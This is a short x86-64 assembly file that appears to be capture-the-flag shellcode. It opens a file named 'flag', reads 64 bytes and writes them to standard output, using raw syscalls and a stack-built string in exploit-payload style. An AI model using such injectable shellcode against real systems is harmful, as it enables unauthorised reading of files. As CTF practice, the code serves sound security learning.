.intel_syntax noprefix
.global _start
_start:
    xor edx,edx
    push rdx
    mov eax,0x67616c66
    push rax
    mov rdi,rsp
    xor eax,eax
    mov al,2
    xor rsi,rsi
    xor rdx,rdx
    syscall
    mov rdi,rax
    xor rax,rax
    sub rsp,0x40
    mov rsi,rsp
    mov dl,0x40
    syscall
    mov rdx,rax
    xor eax,eax
    mov al,1
    push 1
    pop rdi
    syscall
    xor eax,eax
    mov al,60
    xor rdi,rdi
    syscall

